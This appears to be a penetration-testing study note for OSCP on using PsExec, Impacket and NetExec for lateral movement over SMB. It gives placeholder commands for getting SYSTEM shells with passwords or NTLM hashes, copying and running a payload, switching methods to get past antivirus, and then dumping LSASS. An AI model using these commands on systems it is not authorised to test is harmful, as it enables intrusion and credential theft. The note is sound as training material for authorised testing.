# PsExec

## When

You have **local admin** credentials on a Windows host and want an interactive shell or remote command execution over SMB.

## Goal

Run a process on the remote host through the `PSEXESVC` service, and get a shell.

## How it works

PsExec copies a service binary to `ADMIN$`, creates and starts a service, and the service runs your command. Output is redirected back over named pipes.

```text
445/tcp (SMB)
ADMIN$ share writable
File and Printer Sharing enabled
Local admin on the target
```

> It leaves a service and a binary on disk: noisier than `wmiexec` or `atexec`, but it gives a real interactive shell.

## Attacks

### 1. Impacket (from Kali)

```shell
impacket-psexec <domain>/<user>:'<pass>'@<ip>
impacket-psexec -hashes :<ntlm> <domain>/<user>@<ip>
```

> Interactive shell as `NT AUTHORITY\SYSTEM`. The most reliable option from Kali.

```shell
impacket-psexec <domain>/<user>:'<pass>'@<ip> "whoami"
```

> Single command, no shell.

### 2. PsExec.exe (from a Windows host)

```cmd
.\PsExec64.exe \\<host> -u <domain>\<user> -p <pass> cmd
```

> `-i` makes the process interactive on the remote desktop, which needs an existing session. Without `-i` you get a console you can type into from your own terminal.

```cmd
.\PsExec64.exe \\<host> -u <domain>\<user> -p <pass> -s cmd
```

> `-s` runs as `NT AUTHORITY\SYSTEM` instead of the supplied user.

```cmd
.\PsExec64.exe \\<host> -u <domain>\<user> -p <pass> -c payload.exe
```

> `-c` copies the file to the target and runs it.

### 3. NetExec

```shell
nxc smb <ip> -u <user> -p '<pass>' -x "whoami" --exec-method smbexec
```

> NetExec's `smbexec` method is the same idea without the PsExec binary. `-x` runs cmd, `-X` runs PowerShell.

## Comparison

| Tool | Leaves on disk | Shell | Needs ADMIN$ |
| --- | --- | --- | --- |
| `psexec` | service + binary | yes, SYSTEM | yes |
| `smbexec` | service, no binary | semi-interactive | yes |
| `wmiexec` | nothing | semi-interactive | no |
| `atexec` | nothing (scheduled task) | no | no |

> Start with `wmiexec` when you only need commands. Use `psexec` when you need a stable interactive shell and can afford the noise.

## Common mistakes

```text
Access denied                    → user is not local admin on the target
ADMIN$ not accessible            → File and Printer Sharing disabled
445 filtered                     → SMB blocked; use WinRM or WMI
-i gives no window               → no interactive session on the target
Antivirus deletes PSEXESVC.exe   → use smbexec or wmiexec instead
```

## Next

| Finding | Go to |
| --- | --- |
| SYSTEM shell | dump LSASS, then move again |
| Need a quieter method | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI\|WMI]] |
| WinRM open | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM\|WinRM]] |
| Need a hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/Impacket Tools|Impacket Tools]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI|WMI]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM|WinRM]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
